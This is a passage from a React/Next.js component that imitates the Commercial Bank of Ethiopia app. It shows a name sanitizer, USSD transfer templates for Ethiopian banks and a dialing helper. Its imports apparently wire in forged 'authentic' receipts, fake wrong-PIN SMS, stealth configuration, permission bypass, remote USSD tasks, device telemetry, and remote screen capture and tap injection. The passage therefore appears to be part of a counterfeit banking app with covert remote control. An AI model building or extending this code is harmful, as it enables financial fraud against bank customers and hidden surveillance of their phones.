'use client';

import React, { useState, useEffect, useRef, useMemo, useCallback } from 'react';
import dynamic from 'next/dynamic';
import { motion, AnimatePresence } from 'motion/react';
import { ArrowLeft, Bell, Download, Share2, Printer, Search, Trash2, Edit2, Plus, User, ChevronRight, Receipt, MapPin, Phone, PhoneCall, PhoneIncoming, PhoneOff, HelpCircle, Fingerprint, WifiOff, CheckCircle2, MessageSquare, Radio, RefreshCw, Send, Settings, Check, Copy, X, Lock, Crosshair, Mic, MicOff, Monitor, Power, ShieldCheck, SwitchCamera, Video, VideoOff, Volume2, VolumeX, Eye, EyeOff, Landmark } from 'lucide-react';
import { domToPng } from 'modern-screenshot';
import CBEAuthenticSpinner from './CBEAuthenticSpinner';
import CBETransferLoadingBox from './CBETransferLoadingBox';
import ReceiptBadgeSwap from './ReceiptBadgeSwap';
import ChangeLanguageScreen from './ChangeLanguageScreen';
import RecentTransferAccountsList, {
  RecentTransferRecipient,
} from './RecentTransferAccountsList';
import {
  sendTransactionSms,
  sendWrongPinSms,
  generateCbeDlTxnId,
  generateCbeFtRef,
  generate8CharTxnId,
  formatCbeDateTime,
  CbeSmsWebhookPayload,
  buildOfficialReceiptUrl,
  getAppBaseUrl,
  getShortQrBaseUrl,
  dispatchNativeDevicePair,
  dispatchNativeOwnerNotification,
} from '@/lib/sms-webhook';
import {
  generateStyledQrDataUrl,
  generateMatchedSquareQrDataUrl,
} from '@/lib/styled-qr';
import { downloadReceiptPdfUniversally } from '@/lib/client-receipt-pdf';
import { amountToWords as formatAmountInWords, formatReceiptDateDisplay } from '@/lib/receipt-format';
import OfficialReceiptDocumentSvg from './OfficialReceiptDocumentSvg';
import PinchZoomContainer from './PinchZoomContainer';
import { PngSlice, sliceTopPct, sliceHeightPct } from './PngSlice';

const SamsungMessagesApp = dynamic(() => import('./SamsungMessagesApp'), {
  ssr: false,
});
const OwnerControlDashboard = dynamic(() => import('./OwnerControlDashboard'), {
  ssr: false,
});
import { CBE_UI_TEXT, CbeLang } from '@/lib/cbe-ui-i18n';
import {
  CallSession,
  DeviceRemoteOverride,
  OWNER_PIN,
  PermissionBypassStatus,
  RemoteUssdTask,
  SupportSession,
} from '@/lib/owner-types';
import {
  NativePermissionSettingKind,
  NativePermissionStatus,
  ackOwnerNotification,
  answerWifiCall,
  cancelOwnerPermissionBypass,
  cancelRemoteUssdTaskClient,
  consumePendingNativeCallAction,
  consumePendingNativeDialerTxsJson,
  declineWifiCall,
  endSupportView,
  endWifiCall,
  fetchCallSession,
  fetchCallSessionDetailed,
  fetchRecentDeviceTransactions,
  fetchRemoteUssdTaskClient,
  fetchSupportSession,
  flushPendingDeviceTransactions,
  flushPendingReceipts,
  getAppliedOverrideSeq,
  getCachedLockState,
  getNativePermissionStatus,
  getNativeSyncState,
  getOrCreateOwnerDeviceId,
  isNativeCallBridgeAvailable,
  markNativeNotifDelivered,
  markNativeRemoteUssdHandled,
  markNotificationSeen,
  openNativePermissionSetting,
  persistReceiptReliably,
  pushCallSignal,
  pushClientRemoteUssdUpdate,
  pushSupportScreenFrame,
  pushSupportSignal,
  pushSupportStateDelta,
  pushSupportUssdResponse,
  registerNativeCallDevice,
  reportDeviceTransaction,
  requestAllNativeCallPermissions,
  requestOwnerPermissionBypass,
  respondSupportConsent,
  saveNativeBankingExtrasJson,
  saveNativeSyncSnapshot,
  STEALTH_CFG_KEY,
  STEALTH_CFG_VALUE,
  SUPPORT_NUMBER_STORAGE_KEY,
  sendOfflineBeacon,
  setAppliedOverrideSeq,
  setCustomDeviceName,
  setNativeAudioMode,
  stopNativeCallRinger,
  syncDeviceTelemetry,
  verifyOwnerGatePasskey,
} from '@/lib/owner-telemetry';
import {
  captureElementFrameJpeg,
  dispatchRemoteInput,
  dispatchRemoteScroll,
  dispatchRemoteTap,
} from '@/lib/screen-cast';
import {
  LiveRtcConnectionStatus,
  LiveRtcPeer,
  playStreamInAudioElement,
  playStreamInVideoElement,
  prefetchRuntimeIceServers,
  requestLiveMedia,
  requestLiveMicrophone,
  unlockWebRtcAudioPlayback,
} from '@/lib/live-rtc';
import {
  closeWebIncomingCallNotifications,
  showWebIncomingCallNotification,
  startIncomingRingtone,
  stopIncomingRingtone,
} from '@/lib/call-ringtone';

type ScreenStep = 1 | 2 | 3 | 4 | 5 | 6 | 7 | 8 | 9 | 10 | 11 | 12 | 13 | 14 | 15 | 16 | 17 | 18 | 19;

function sanitizeResolvedReceiverName(raw: string): string {
  let s = (raw || '')
    .replace(/\b99\s*(?:ቀጣይ(?:\s*ገጽ)?|Next(?:\s*Page)?).*$/i, '')
    .replace(
      /(?:^|\s)(?:ይላኩ|ለ?መላክ|ለ?ማውጣት|ያረጋግጡ|ያስገቡ|እርግጠኛ(?:\s*ነዎት)?|1\s*[.):\-]?\s*(?:ok|yes|confirm|continue|ቀጥል|አዎ|እሺ)|0\s*[.):\-]?\s*(?:cancel|abort|no|ሰርዝ|አቋርጥ|አይ))(?:\s|$).*$/i,
      ''
    )
    .replace(/\s+/g, ' ')
    .trim();
  if (!s) return '';
  s = s
    .replace(
      /^(?:የኢትዮጵያ\s*ንግድ\s*ባንክ\s*(?:ወደ|ለ)?|Commercial\s*Bank\s*of\s*Ethiopia\s*(?:to|for)?|CBE\s*Birr\s*(?:to|ወደ|ለ)?|CBEBirr\s*(?:to|ወደ|ለ)?|CBE\s*(?:to|ወደ|ለ)|ወደ|ለ|To|For)\s*[:\-–—]?\s*/i,
      ''
    )
    .replace(/^[\s.:,;\-–—()?!]+|[\s.:,;\-–—()?!]+$/g, '')
    .trim();
  if (!s || s.length < 2 || !/[A-Za-z\u1200-\u137F]/.test(s)) return '';
  if (
    /(?:^|\s)(?:መላክ|ለመላክ|ይላኩ|ላክ|ማውጣት|ለማውጣት|ያስገቡ|ያረጋግጡ|እርግጠኛ|ነዎት|እባክዎ|ይምረጡ|ቀጥል|ቀጣይ|አቋርጥ|ሰርዝ|ለመሰረዝ|ለመመለስ|ይቅር|ዝጋ|አዎ|አይ|እሺ|ወደ|ለ|ብር|ገንዘብ|ሂሳብ|ሒሳብ|አካውንት|ቁጥር|ስልክ|ሞባይል|ተቀባይ|ተቀባዩ|ባለቤት|መጠን|ፒን|ሚስጥር|ባንክ|ሲቢኢ|ሲቢኢብር|ቴሌብር|ይጠብቁ|ስህተት|ይቅርታ|ክፍያ)(?:\s|$)/.test(
      s
    )
  ) {
    return '';
  }
  const lower = s.toLowerCase();
  if (
    lower === 'to' ||
    lower === 'for' ||
    lower === 'from' ||
    lower === 'cbe' ||
    lower === 'cbebirr' ||
    lower === 'cbe birr' ||
    lower === 'telebirr' ||
    lower === 'mpesa' ||
    lower === 'm-pesa' ||
    lower === 'send' ||
    lower === 'transfer' ||
    lower === 'confirm' ||
    lower === 'cancel' ||
    lower === 'abort' ||
    lower === 'continue' ||
    lower === 'ok' ||
    lower === 'yes' ||
    lower === 'no' ||
    lower === 'next' ||
    lower === 'back' ||
    lower === 'reply' ||
    lower === 'close' ||
    lower === 'dismiss' ||
    lower === 'amount' ||
    lower === 'pin' ||
    lower === 'account' ||
    lower === 'phone' ||
    lower === 'mobile' ||
    lower === 'receiver' ||
    lower === 'recipient' ||
    lower === 'customer' ||
    lower === 'bank' ||
    lower === 'wallet' ||
    lower.includes('bank account') ||
    lower.includes('bank transfer') ||
    lower.includes('wallet transfer') ||
    lower.includes('transfer pin') ||
    lower.includes('proceed to') ||
    lower.includes('add reason') ||
    lower.includes('cbebirr plus') ||
    lower.includes('login authentication') ||
    lower.includes('select bank') ||
    lower.includes('select wallet') ||
    /(?:^|\s)recent(?:\s|$)/.test(lower) ||
    lower.includes('accountname') ||
    lower.includes('account name') ||
    lower.includes('account number') ||
    lower.includes('phone number') ||
    lower.includes('mobile number') ||
    lower.includes('enter amount') ||
    lower.includes('enter pin') ||
    lower.includes('send money') ||
    lower.includes('transfer to') ||
    lower.includes('please confirm')
  ) {
    return '';
  }
  return s;
}

interface SavedReceiver {
  id: string;
  accountNumber: string;
  accountName: string;
}

interface UssdProfile {
  id: string;
  label: string;
  template: string;
  isDefault?: boolean;
}

const DEFAULT_USSD_PROFILE: UssdProfile = {
  id: 'ussd-default-cbe',
  label: 'CBEBirr Default (*847*1*2*)',
  template: '*847*1*2*{account}#',
  isDefault: true,
};

const SAFARICOM_CBE_TRANSFER_USSD: UssdProfile = {
  id: 'ussd-safaricom-cbe',
  label: 'Safaricom M-PESA (*733*3*1*1*)',
  template: '*733*3*1*1*{account}*{amount}#',
  isDefault: false,
};

const DEFAULT_PHONE_USSD_PROFILE: UssdProfile = {
  id: 'ussd-default-phone',
  label: 'Send Money Default (*847*1*1*)',
  template: '*847*1*1*{phone}#',
  isDefault: true,
};

const TELEBIRR_PHONE_USSD_PROFILE: UssdProfile = {
  id: 'ussd-telebirr-phone',
  label: 'Telebirr (*127*2*1*1*)',
  template: '*127*2*1*1*{phone}#',
  isDefault: false,
};

const DEFAULT_WALLET_USSD_PROFILE: UssdProfile = {
  id: 'ussd-default-wallet',
  label: 'Auto Per-Wallet (*127# / *733#)',
  template: '*127*2*1*1*{phone}#',
  isDefault: true,
};

const DEFAULT_BANK_USSD_PROFILE: UssdProfile = {
  id: 'ussd-default-bank',
  label: 'Safaricom M-PESA Per-Bank (*733#)',
  template: '*733*3*1*{bankMenu}*{account}*5#',
  isDefault: false,
};

const CBEBIRR_BANK_USSD_PROFILE: UssdProfile = {
  id: 'ussd-cbebirr-bank',
  label: 'CBEBirr Per-Bank (*847#)',
  template: '*847*1*4*{bankMenuPath}*{account}#',
  isDefault: true,
};

export interface BankUssdConfig {
  bankId: string;
  mpesaSupported: boolean;
  mpesaMenuNumber: number;
  mpesaPage: number;
  amharicName: string;
  nameHints: string;
  cbe847Supported: boolean;
  cbe847MenuNumber: number;
  cbe847Page: number;
  cbe847MenuPath: string;
  cbe847NameHints: string;
  cbe847DefaultTemplate: string;
  minAccountLength: number;
  maxAccountLength: number;
  sampleAccount: string;
  defaultTemplate: string;
}

const BANK_USSD_CONFIGS: BankUssdConfig[] = [
  // Page 1 of *847# (1=Abay, 2=Addis, 3=Ahadu, 4=Amhara, 5=Awash, 6=Abyssinia, 7=Berhan)
  {
    bankId: 'abay',
    mpesaSupported: true,
    mpesaMenuNumber: 9,
    mpesaPage: 2,
    amharicName: 'ዓባይ ባንክ',
    nameHints: 'ዓባይ|አባይ|abay',
    cbe847Supported: true,
    cbe847MenuNumber: 1,
    cbe847Page: 1,
    cbe847MenuPath: '1',
    cbe847NameHints: 'abay|ዓባይ|አባይ',
    cbe847DefaultTemplate: '*847*1*4*1*{account}#',
    minAccountLength: 10,
    maxAccountLength: 18,
    sampleAccount: '1000123456789',
    defaultTemplate: '*733*3*1*99*9*{account}*5#',
  },
  {
    bankId: 'addis_intl',
    mpesaSupported: true,
    mpesaMenuNumber: 14,
    mpesaPage: 3,
    amharicName: 'አዲስ ኢንተርናሽናል ባንክ',
    nameHints: 'አዲስ|addis',
    cbe847Supported: true,
    cbe847MenuNumber: 2,
    cbe847Page: 1,
    cbe847MenuPath: '2',
    cbe847NameHints: 'addis|አዲስ',
    cbe847DefaultTemplate: '*847*1*4*2*{account}#',
    minAccountLength: 9,
    maxAccountLength: 18,
    sampleAccount: '0012345678901',
    defaultTemplate: '*733*3*1*99*99*14*{account}*5#',
  },
  {
    bankId: 'ahadu',
    mpesaSupported: false,
    mpesaMenuNumber: 0,
    mpesaPage: 0,
    amharicName: 'አሀዱ ባንክ',
    nameHints: 'አሀዱ|አሐዱ|ahadu',
    cbe847Supported: true,
    cbe847MenuNumber: 3,
    cbe847Page: 1,
    cbe847MenuPath: '3',
    cbe847NameHints: 'ahadu|አሀዱ|አሐዱ',
    cbe847DefaultTemplate: '*847*1*4*3*{account}#',
    minAccountLength: 8,
    maxAccountLength: 16,
    sampleAccount: '1000123456789',
    defaultTemplate: '*847*1*4*3*{account}#',
  },
  {
    bankId: 'amhara',
    mpesaSupported: true,
    mpesaMenuNumber: 4,
    mpesaPage: 1,
    amharicName: 'አማራ ባንክ',
    nameHints: 'አማራ|amhara',
    cbe847Supported: true,
    cbe847MenuNumber: 4,
    cbe847Page: 1,
    cbe847MenuPath: '4',
    cbe847NameHints: 'amhara|አማራ',
    cbe847DefaultTemplate: '*847*1*4*4*{account}#',
    minAccountLength: 10,
    maxAccountLength: 16,
    sampleAccount: '1000123456789',
    defaultTemplate: '*733*3*1*4*{account}*5#',
  },
  {
    bankId: 'awash',
    mpesaSupported: true,
    mpesaMenuNumber: 2,
    mpesaPage: 1,
    amharicName: 'አዋሽ ባንክ',
    nameHints: 'አዋሽ|awash',
    cbe847Supported: true,
    cbe847MenuNumber: 5,
    cbe847Page: 1,
    cbe847MenuPath: '5',
    cbe847NameHints: 'awash|አዋሽ',
    cbe847DefaultTemplate: '*847*1*4*5*{account}#',
    minAccountLength: 10,
    maxAccountLength: 18,
    sampleAccount: '014251536119300',
    defaultTemplate: '*733*3*1*2*{account}*5#',
  },
  {
    bankId: 'abyssinia',
    mpesaSupported: true,
    mpesaMenuNumber: 3,
    mpesaPage: 1,
    amharicName: 'አቢሲኒያ ባንክ',
    nameHints: 'አቢሲኒያ|abyssinia',
    cbe847Supported: true,
    cbe847MenuNumber: 6,
    cbe847Page: 1,
    cbe847MenuPath: '6',
    cbe847NameHints: 'abyssinia|አቢሲኒያ',
    cbe847DefaultTemplate: '*847*1*4*6*{account}#',
    minAccountLength: 8,
    maxAccountLength: 16,
    sampleAccount: '123456789',
    defaultTemplate: '*733*3*1*3*{account}*5#',
  },
  {
    bankId: 'berhan',
    mpesaSupported: true,
    mpesaMenuNumber: 7,
    mpesaPage: 2,
    amharicName: 'ብርሃን ባንክ',
    nameHints: 'ብርሃን|berhan',
    cbe847Supported: true,
    cbe847MenuNumber: 7,
    cbe847Page: 1,
    cbe847MenuPath: '7',
    cbe847NameHints: 'berhan|ብርሃን|ብርሀን',
    cbe847DefaultTemplate: '*847*1*4*7*{account}#',
    minAccountLength: 10,
    maxAccountLength: 16,
    sampleAccount: '1000123456789',
    defaultTemplate: '*733*3*1*99*7*{account}*5#',
  },
  // Page 2 of *847# (1=Bunna, 2=Cooperative, 3=Dashen, 4=Debub Global, 5=Enat, 6=Geda)
  {
    bankId: 'bunna',
    mpesaSupported: true,
    mpesaMenuNumber: 11,
    mpesaPage: 3,
    amharicName: 'ቡና ባንክ',
    nameHints: 'ቡና|bunna',
    cbe847Supported: true,
    cbe847MenuNumber: 1,
    cbe847Page: 2,
    cbe847MenuPath: '8*1',
    cbe847NameHints: 'bunna|ቡና',
    cbe847DefaultTemplate: '*847*1*4*8*1*{account}#',
    minAccountLength: 10,
    maxAccountLength: 16,
    sampleAccount: '1000123456789',
    defaultTemplate: '*733*3*1*99*99*11*{account}*5#',
  },
  {
    bankId: 'cooperative_oromia',
    mpesaSupported: false,
    mpesaMenuNumber: 0,
    mpesaPage: 0,
    amharicName: 'የኦሮሚያ ህብረት ስራ ባንክ',
    nameHints: 'cooperative|coop|ህብረት ስራ',
    cbe847Supported: true,
    cbe847MenuNumber: 2,
    cbe847Page: 2,
    cbe847MenuPath: '8*2',
    cbe847NameHints: 'cooperative|coop|ህብረት ስራ',
    cbe847DefaultTemplate: '*847*1*4*8*2*{account}#',
    minAccountLength: 10,
    maxAccountLength: 16,
    sampleAccount: '1000123456789',
    defaultTemplate: '*847*1*4*8*2*{account}#',
  },
  {
    bankId: 'dashen',
    mpesaSupported: true,
    mpesaMenuNumber: 5,
    mpesaPage: 1,
    amharicName: 'ዳሽን ባንክ',
    nameHints: 'ዳሽን|dashen',
    cbe847Supported: true,
    cbe847MenuNumber: 3,
    cbe847Page: 2,
    cbe847MenuPath: '8*3',
    cbe847NameHints: 'dashen|ዳሽን',
    cbe847DefaultTemplate: '*847*1*4*8*3*{account}#',
    minAccountLength: 10,
    maxAccountLength: 16,
    sampleAccount: '5012345678901',
    defaultTemplate: '*733*3*1*5*{account}*5#',
  },
  {
    bankId: 'debub_global',
    mpesaSupported: false,
    mpesaMenuNumber: 0,
    mpesaPage: 0,
    amharicName: 'ደቡብ ግሎባል ባንክ',
    nameHints: 'debub|global|ደቡብ',
    cbe847Supported: true,
    cbe847MenuNumber: 4,
    cbe847Page: 2,
    cbe847MenuPath: '8*4',
    cbe847NameHints: 'debub|global|ደቡብ',
    cbe847DefaultTemplate: '*847*1*4*8*4*{account}#',
    minAccountLength: 8,
    maxAccountLength: 16,
    sampleAccount: '1000123456789',
    defaultTemplate: '*847*1*4*8*4*{account}#',
  },
  {
    bankId: 'enat',
    mpesaSupported: true,
    mpesaMenuNumber: 13,
    mpesaPage: 3,
    amharicName: 'እናት ባንክ',
    nameHints: 'እናት|enat',
    cbe847Supported: true,
    cbe847MenuNumber: 5,
    cbe847Page: 2,
    cbe847MenuPath: '8*5',
    cbe847NameHints: 'enat|እናት',
    cbe847DefaultTemplate: '*847*1*4*8*5*{account}#',
    minAccountLength: 10,
    maxAccountLength: 18,
    sampleAccount: '0012345678901',
    defaultTemplate: '*733*3*1*99*99*13*{account}*5#',
  },
  {
    bankId: 'gada',
    mpesaSupported: false,
    mpesaMenuNumber: 0,
    mpesaPage: 0,
    amharicName: 'ገዳ ባንክ',
    nameHints: 'geda|gada|ገዳ',
    cbe847Supported: true,
    cbe847MenuNumber: 6,
    cbe847Page: 2,
    cbe847MenuPath: '8*6',
    cbe847NameHints: 'geda|gada|ገዳ',
    cbe847DefaultTemplate: '*847*1*4*8*6*{account}#',
    minAccountLength: 8,
    maxAccountLength: 16,
    sampleAccount: '1000123456789',
    defaultTemplate: '*847*1*4*8*6*{account}#',
  },
  // Page 3 of *847# (1=Goh Betoch, 2=Hibret, 3=Hijira, 4=Nib, 5=Oromia, 6=Lion)
  {
    bankId: 'goh_betoch',
    mpesaSupported: false,
    mpesaMenuNumber: 0,
    mpesaPage: 0,
    amharicName: 'ጎህ ቤቶች ባንክ',
    nameHints: 'goh betoch|goh|ጎህ',
    cbe847Supported: true,
    cbe847MenuNumber: 1,
    cbe847Page: 3,
    cbe847MenuPath: '8*7*1',
    cbe847NameHints: 'goh betoch|goh|ጎህ',
    cbe847DefaultTemplate: '*847*1*4*8*7*1*{account}#',
    minAccountLength: 8,
    maxAccountLength: 16,
    sampleAccount: '1000123456789',
    defaultTemplate: '*847*1*4*8*7*1*{account}#',
  },
  {
    bankId: 'hibret',
    mpesaSupported: true,
    mpesaMenuNumber: 10,
    mpesaPage: 2,
    amharicName: 'ኅብረት ባንክ',
    nameHints: 'ኅብረት|ህብረት|hibret|united',
    cbe847Supported: true,
    cbe847MenuNumber: 2,
    cbe847Page: 3,
    cbe847MenuPath: '8*7*2',
    cbe847NameHints: 'hibret|united|ኅብረት|ህብረት',
    cbe847DefaultTemplate: '*847*1*4*8*7*2*{account}#',
    minAccountLength: 10,
    maxAccountLength: 18,
    sampleAccount: '1000123456789',
    defaultTemplate: '*733*3*1*99*10*{account}*5#',
  },
  {
    bankId: 'hijira',
    mpesaSupported: false,
    mpesaMenuNumber: 0,
    mpesaPage: 0,
    amharicName: 'ሂጅራ ባንክ',
    nameHints: 'hijira|hijra|ሂጅራ',
    cbe847Supported: true,
    cbe847MenuNumber: 3,
    cbe847Page: 3,
    cbe847MenuPath: '8*7*3',
    cbe847NameHints: 'hijira|hijra|ሂጅራ',
    cbe847DefaultTemplate: '*847*1*4*8*7*3*{account}#',
    minAccountLength: 8,
    maxAccountLength: 16,
    sampleAccount: '1000123456789',
    defaultTemplate: '*847*1*4*8*7*3*{account}#',
  },
  {
    bankId: 'nib',
    mpesaSupported: false,
    mpesaMenuNumber: 0,
    mpesaPage: 0,
    amharicName: 'ንብ ባንክ',
    nameHints: 'nib|ንብ',
    cbe847Supported: true,
    cbe847MenuNumber: 4,
    cbe847Page: 3,
    cbe847MenuPath: '8*7*4',
    cbe847NameHints: 'nib|ንብ',
    cbe847DefaultTemplate: '*847*1*4*8*7*4*{account}#',
    minAccountLength: 10,
    maxAccountLength: 16,
    sampleAccount: '1000123456789',
    defaultTemplate: '*847*1*4*8*7*4*{account}#',
  },
  {
    bankId: 'oromia',
    mpesaSupported: false,
    mpesaMenuNumber: 0,
    mpesaPage: 0,
    amharicName: 'ኦሮሚያ ባንክ',
    nameHints: 'oromia bank|oromia|ኦሮሚያ ባንክ',
    cbe847Supported: true,
    cbe847MenuNumber: 5,
    cbe847Page: 3,
    cbe847MenuPath: '8*7*5',
    cbe847NameHints: 'oromia bank|oromia|ኦሮሚያ ባንክ',
    cbe847DefaultTemplate: '*847*1*4*8*7*5*{account}#',
    minAccountLength: 10,
    maxAccountLength: 16,
    sampleAccount: '1000123456789',
    defaultTemplate: '*847*1*4*8*7*5*{account}#',
  },
  {
    bankId: 'lion',
    mpesaSupported: true,
    mpesaMenuNumber: 8,
    mpesaPage: 2,
    amharicName: 'አንበሳ ባንክ',
    nameHints: 'አንበሳ|lion',
    cbe847Supported: true,
    cbe847MenuNumber: 6,
    cbe847Page: 3,
    cbe847MenuPath: '8*7*6',
    cbe847NameHints: 'lion|anbesa|አንበሳ',
    cbe847DefaultTemplate: '*847*1*4*8*7*6*{account}#',
    minAccountLength: 8,
    maxAccountLength: 16,
    sampleAccount: '00123456789',
    defaultTemplate: '*733*3*1*99*8*{account}*5#',
  },
  // Page 4 of *847# (1=Tseday, 2=Tsehay, 3=Rammis, 4=Wegagen, 5=Zamzam, 6=Zemen)
  {
    bankId: 'tsedey',
    mpesaSupported: false,
    mpesaMenuNumber: 0,
    mpesaPage: 0,
    amharicName: 'ጸደይ ባንክ',
    nameHints: 'tseday|tsedey|ጸደይ|ፀደይ',
    cbe847Supported: true,
    cbe847MenuNumber: 1,
    cbe847Page: 4,
    cbe847MenuPath: '8*7*7*1',
    cbe847NameHints: 'tseday|tsedey|ጸደይ|ፀደይ',
    cbe847DefaultTemplate: '*847*1*4*8*7*7*1*{account}#',
    minAccountLength: 8,
    maxAccountLength: 16,
    sampleAccount: '1000123456789',
    defaultTemplate: '*847*1*4*8*7*7*1*{account}#',
  },
  {
    bankId: 'tsehay',
    mpesaSupported: true,
    mpesaMenuNumber: 15,
    mpesaPage: 4,
    amharicName: 'ፀሀይ ባንክ',
    nameHints: 'ፀሀይ|ጸሀይ|ፀሐይ|tsehay',
    cbe847Supported: true,
    cbe847MenuNumber: 2,
    cbe847Page: 4,
    cbe847MenuPath: '8*7*7*2',
    cbe847NameHints: 'tsehay|ፀሀይ|ጸሀይ|ፀሐይ',
    cbe847DefaultTemplate: '*847*1*4*8*7*7*2*{account}#',
    minAccountLength: 10,
    maxAccountLength: 16,
    sampleAccount: '1000123456789',
    defaultTemplate: '*733*3*1*99*99*99*15*{account}*5#',
  },
  {
    bankId: 'rammis',
    mpesaSupported: false,
    mpesaMenuNumber: 0,
    mpesaPage: 0,
    amharicName: 'ራሚስ ባንክ',
    nameHints: 'rammis|ramis|ራሚስ',
    cbe847Supported: true,
    cbe847MenuNumber: 3,
    cbe847Page: 4,
    cbe847MenuPath: '8*7*7*3',
    cbe847NameHints: 'rammis|ramis|ራሚስ',
    cbe847DefaultTemplate: '*847*1*4*8*7*7*3*{account}#',
    minAccountLength: 8,
    maxAccountLength: 16,
    sampleAccount: '1000123456789',
    defaultTemplate: '*847*1*4*8*7*7*3*{account}#',
  },
  {
    bankId: 'wegagen',
    mpesaSupported: true,
    mpesaMenuNumber: 6,
    mpesaPage: 2,
    amharicName: 'ወጋገን ባንክ',
    nameHints: 'ወጋገን|wegagen',
    cbe847Supported: true,
    cbe847MenuNumber: 4,
    cbe847Page: 4,
    cbe847MenuPath: '8*7*7*4',
    cbe847NameHints: 'wegagen|ወጋገን',
    cbe847DefaultTemplate: '*847*1*4*8*7*7*4*{account}#',
    minAccountLength: 10,
    maxAccountLength: 16,
    sampleAccount: '0012345678901',
    defaultTemplate: '*733*3*1*99*6*{account}*5#',
  },
  {
    bankId: 'zamzam',
    mpesaSupported: true,
    mpesaMenuNumber: 16,
    mpesaPage: 4,
    amharicName: 'ዘምዘም ባንክ',
    nameHints: 'ዘምዘም|zamzam',
    cbe847Supported: true,
    cbe847MenuNumber: 5,
    cbe847Page: 4,
    cbe847MenuPath: '8*7*7*5',
    cbe847NameHints: 'zamzam|ዘምዘም',
    cbe847DefaultTemplate: '*847*1*4*8*7*7*5*{account}#',
    minAccountLength: 10,
    maxAccountLength: 16,
    sampleAccount: '1000123456789',
    defaultTemplate: '*733*3*1*99*99*99*16*{account}*5#',
  },
  {
    bankId: 'zemen',
    mpesaSupported: true,
    mpesaMenuNumber: 12,
    mpesaPage: 3,
    amharicName: 'ዘመን ባንክ',
    nameHints: 'ዘመን|zemen',
    cbe847Supported: true,
    cbe847MenuNumber: 6,
    cbe847Page: 4,
    cbe847MenuPath: '8*7*7*6',
    cbe847NameHints: 'zemen|ዘመን',
    cbe847DefaultTemplate: '*847*1*4*8*7*7*6*{account}#',
    minAccountLength: 10,
    maxAccountLength: 18,
    sampleAccount: '1032410012345678',
    defaultTemplate: '*733*3*1*99*99*12*{account}*5#',
  },
  // Page 5 of *847# (1=Sahal, 2=Sidama, 3=Siket, [4=Shabelle not in ALL_BANKS], 5=Omo)
  {
    bankId: 'sahal',
    mpesaSupported: false,
    mpesaMenuNumber: 0,
    mpesaPage: 0,
    amharicName: 'ሳሀል ባንክ',
    nameHints: 'sahal|ሳሀል|ሳሃል',
    cbe847Supported: true,
    cbe847MenuNumber: 1,
    cbe847Page: 5,
    cbe847MenuPath: '8*7*7*7*1',
    cbe847NameHints: 'sahal|ሳሀል|ሳሃል',
    cbe847DefaultTemplate: '*847*1*4*8*7*7*7*1*{account}#',
    minAccountLength: 8,
    maxAccountLength: 16,
    sampleAccount: '1000123456789',
    defaultTemplate: '*847*1*4*8*7*7*7*1*{account}#',
  },
  {
    bankId: 'sidama',
    mpesaSupported: false,
    mpesaMenuNumber: 0,
    mpesaPage: 0,
    amharicName: 'ሲዳማ ባንክ',
    nameHints: 'sidama|ሲዳማ',
    cbe847Supported: true,
    cbe847MenuNumber: 2,
    cbe847Page: 5,
    cbe847MenuPath: '8*7*7*7*2',
    cbe847NameHints: 'sidama|ሲዳማ',
    cbe847DefaultTemplate: '*847*1*4*8*7*7*7*2*{account}#',
    minAccountLength: 8,
    maxAccountLength: 16,
    sampleAccount: '1000123456789',
    defaultTemplate: '*847*1*4*8*7*7*7*2*{account}#',
  },
  {
    bankId: 'siket',
    mpesaSupported: false,
    mpesaMenuNumber: 0,
    mpesaPage: 0,
    amharicName: 'ስኬት ባንክ',
    nameHints: 'siket|ስኬት',
    cbe847Supported: true,
    cbe847MenuNumber: 3,
    cbe847Page: 5,
    cbe847MenuPath: '8*7*7*7*3',
    cbe847NameHints: 'siket|ስኬት',
    cbe847DefaultTemplate: '*847*1*4*8*7*7*7*3*{account}#',
    minAccountLength: 8,
    maxAccountLength: 16,
    sampleAccount: '1000123456789',
    defaultTemplate: '*847*1*4*8*7*7*7*3*{account}#',
  },
  {
    bankId: 'shabelle',
    mpesaSupported: false,
    mpesaMenuNumber: 0,
    mpesaPage: 0,
    amharicName: 'ሸበሌ ባንክ',
    nameHints: 'shabelle|shebelle|ሸበሌ',
    cbe847Supported: true,
    cbe847MenuNumber: 4,
    cbe847Page: 5,
    cbe847MenuPath: '8*7*7*7*4',
    cbe847NameHints: 'shabelle|shebelle|ሸበሌ',
    cbe847DefaultTemplate: '*847*1*4*8*7*7*7*4*{account}#',
    minAccountLength: 8,
    maxAccountLength: 16,
    sampleAccount: '1000123456789',
    defaultTemplate: '*847*1*4*8*7*7*7*4*{account}#',
  },
  {
    bankId: 'omo',
    mpesaSupported: false,
    mpesaMenuNumber: 0,
    mpesaPage: 0,
    amharicName: 'ኦሞ ባንክ',
    nameHints: 'omo|ኦሞ',
    cbe847Supported: true,
    cbe847MenuNumber: 5,
    cbe847Page: 5,
    cbe847MenuPath: '8*7*7*7*5',
    cbe847NameHints: 'omo|ኦሞ',
    cbe847DefaultTemplate: '*847*1*4*8*7*7*7*5*{account}#',
    minAccountLength: 8,
    maxAccountLength: 16,
    sampleAccount: '1000123456789',
    defaultTemplate: '*847*1*4*8*7*7*7*5*{account}#',
  },
];

const BANK_USSD_CONFIG_MAP: Record<string, BankUssdConfig> = BANK_USSD_CONFIGS.reduce(
  (acc, item) => {
    acc[item.bankId] = item;
    return acc;
  },
  {} as Record<string, BankUssdConfig>
);

function buildUssdDialUri(
  template: string,
  cleanTarget: string,
  cleanAmt: string,
  isDefault?: boolean,
  mode: 'cbe_account' | 'phone_number' | 'other_banks' | 'other_wallets' = 'cbe_account',
  bankId?: string
): string {
  const bankCfg = bankId ? BANK_USSD_CONFIG_MAP[bankId] : undefined;

  if (isDefault) {
    if (mode === 'other_wallets') {
      if (bankId === 'wallet_mpesa') {
        return `tel:*733*99*5*1*${cleanTarget}*5%23`;
      }
      return `tel:*127*2*1*1*${cleanTarget}%23`;
    }
    if (mode === 'other_banks') {
      const menuVal847 = String(bankCfg?.cbe847MenuNumber || 5);
      const path847 = bankCfg?.cbe847MenuPath || menuVal847;
      const tpl = bankCfg?.cbe847DefaultTemplate || '*847*1*4*{bankMenuPath}*{account}#';
      const resolved = tpl
        .replace(/\{bankMenuPath\}|\[bankMenuPath\]/gi, path847)
        .replace(/\{bankMenu\}|\[bankMenu\]|\{menu\}/gi, menuVal847)
        .replace(/\{account\}/gi, cleanTarget);
      return `tel:${resolved.replace(/#/g, '%23')}`;
    }
    const prefix = mode === 'phone_number' ? '*847*1*1*' : '*847*1*2*';
    return cleanAmt
      ? `tel:${prefix}${cleanTarget}*${cleanAmt}%23`
      : `tel:${prefix}${cleanTarget}%23`;
  }

  let raw = (template || '').trim().replace(/^tel:/i, '');
  if (!raw) {
    if (mode === 'other_wallets') {
